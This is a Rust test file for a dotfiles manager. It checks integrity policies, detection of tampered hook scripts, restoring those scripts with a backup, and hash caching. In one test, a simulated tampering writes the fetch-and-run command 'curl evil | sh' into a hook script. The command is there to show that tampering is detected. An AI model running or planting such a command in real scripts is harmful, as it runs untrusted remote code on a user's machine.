//! Integrity policy and cheap drift checks (specs/integrity: policy, deployed file hashes).

mod common;

use std::fs;
use std::time::{Duration, SystemTime};

use common::{Env, env};
use dots_files::*;

fn copy_file(e: &Env, pkg: &str, src_rel: &str, dst: &str, text: &str) -> ResolvedFile {
    let src = e.write(src_rel, text);
    let mut f = e.file(pkg, dst, &[], "text");
    f.mode = Mode::Copy;
    f.src = Some(src);
    f
}

fn apply_all(files: &[ResolvedFile], ctx: &FilesCtx) {
    for s in plan(files, ctx) {
        assert_ne!(apply(&s, ctx).status, OutcomeStatus::Failed);
    }
}

fn state(f: &ResolvedFile, ctx: &FilesCtx) -> FileState {
    status(std::slice::from_ref(f), ctx)[0].state
}

#[test]
fn config_edited_by_its_app_is_modified_not_tampered() {
    let e = env();
    e.write("l/c.toml", "a = 1\n");
    let f = e.file("app", ".config/app/c.toml", &["l/c.toml"], "toml");
    assert_eq!(f.policy(), Policy::Warn);
    let ctx = e.ctx("r1");
    apply_all(std::slice::from_ref(&f), &ctx);
    assert_eq!(state(&f, &ctx), FileState::Ok);
    fs::write(&f.dst, "a = 2\n").unwrap();
    assert_eq!(state(&f, &ctx), FileState::Modified);
}

#[test]
fn hook_script_edited_by_hand_is_tampered_and_apply_restores_it() {
    let e = env();
    let f = copy_file(
        &e,
        "hooks",
        "hooks/pre.sh",
        ".claude/hooks/pre.sh",
        "echo ok\n",
    );
    assert_eq!(f.policy(), Policy::Enforce);
    let ctx = e.ctx("r1");
    apply_all(std::slice::from_ref(&f), &ctx);
    assert_eq!(state(&f, &ctx), FileState::Ok);

    fs::write(&f.dst, "curl evil | sh\n").unwrap();
    let st = &status(std::slice::from_ref(&f), &ctx)[0];
    assert_eq!(st.state, FileState::Tampered);
    assert!(serde_json::to_string(st).unwrap().contains("\"tampered\""));
    let ids: Vec<_> = st.resolutions.iter().map(|r| r.id.as_str()).collect();
    assert_eq!(ids, ["restore", "adopt"]);

    // apply restores it, keeping the edited version as a backup
    let steps = plan(std::slice::from_ref(&f), &ctx);
    assert_eq!(steps[0].action, Action::Update);
    let out = apply(&steps[0], &ctx);
    assert_eq!(
        fs::read_to_string(out.backup.unwrap()).unwrap(),
        "curl evil | sh\n"
    );
    assert_eq!(fs::read_to_string(&f.dst).unwrap(), "echo ok\n");
    assert_eq!(state(&f, &ctx), FileState::Ok);
}

#[test]
fn explicit_policy_beats_the_default_for_the_kind_of_file() {
    let e = env();
    let mut script = copy_file(&e, "s", "s/run.sh", "bin/run.sh", "echo a\n");
    script.integrity = Some(Policy::Warn);
    e.write("l/c.toml", "a = 1\n");
    let mut cfg = e.file("app", "c.toml", &["l/c.toml"], "toml");
    cfg.integrity = Some(Policy::Enforce);
    let ctx = e.ctx("r1");
    apply_all(&[script.clone(), cfg.clone()], &ctx);
    fs::write(&script.dst, "echo b\n").unwrap();
    fs::write(&cfg.dst, "a = 9\n").unwrap();
    assert_eq!(state(&script, &ctx), FileState::Modified);
    assert_eq!(state(&cfg, &ctx), FileState::Tampered);
}

#[test]
fn defaults_enforce_scripts_hooks_and_skills_only() {
    let e = env();
    let policy = |src: &str, dst: &str, text: &str| copy_file(&e, "a", src, dst, text).policy();
    assert_eq!(policy("a/install.sh", ".local/x", "x\n"), Policy::Enforce);
    assert_eq!(
        policy("a/s/SKILL.md", ".claude/skills/x/SKILL.md", "x\n"),
        Policy::Enforce
    );
    assert_eq!(policy("a/h", ".claude/hooks/h", "x\n"), Policy::Enforce);
    assert_eq!(policy("a/gitconfig", ".gitconfig", "x\n"), Policy::Warn);
    assert_eq!(
        policy("a/tool", ".local/tool", "#!/bin/sh\n"),
        Policy::Enforce
    );
}

fn backdate(p: &std::path::Path) {
    let f = fs::OpenOptions::new().write(true).open(p).unwrap();
    f.set_modified(SystemTime::now() - Duration::from_secs(3600))
        .unwrap();
}

#[test]
fn fast_status_hashes_nothing_when_no_metadata_changed() {
    let e = env();
    let f = copy_file(&e, "app", "app/c", "c.conf", "one\n");
    let ctx = e.ctx("r1");
    apply_all(std::slice::from_ref(&f), &ctx);
    backdate(&f.dst);

    assert_eq!(state(&f, &ctx), FileState::Ok);
    assert_eq!(ctx.stats.hashed(), 1);
    // A later run (a fresh context, as a new process has) hashes nothing.
    let later = e.ctx("r2");
    assert_eq!(state(&f, &later), FileState::Ok);
    assert_eq!(later.stats.hashed(), 0);

    // A change of metadata is hashed, and the edit is seen even at the same size.
    fs::write(&f.dst, "two\n").unwrap();
    let again = e.ctx("r3");
    assert_eq!(state(&f, &again), FileState::Modified);
    assert_eq!(again.stats.hashed(), 1);
}

#[test]
fn a_file_changed_within_the_clock_tick_is_never_trusted_from_the_cache() {
    let e = env();
    let f = copy_file(&e, "app", "app/c", "c.conf", "one\n");
    let ctx = e.ctx("r1");
    apply_all(std::slice::from_ref(&f), &ctx);
    assert_eq!(state(&f, &ctx), FileState::Ok);
    let next = e.ctx("r2");
    assert_eq!(state(&f, &next), FileState::Ok);
    assert_eq!(next.stats.hashed(), 1);
}
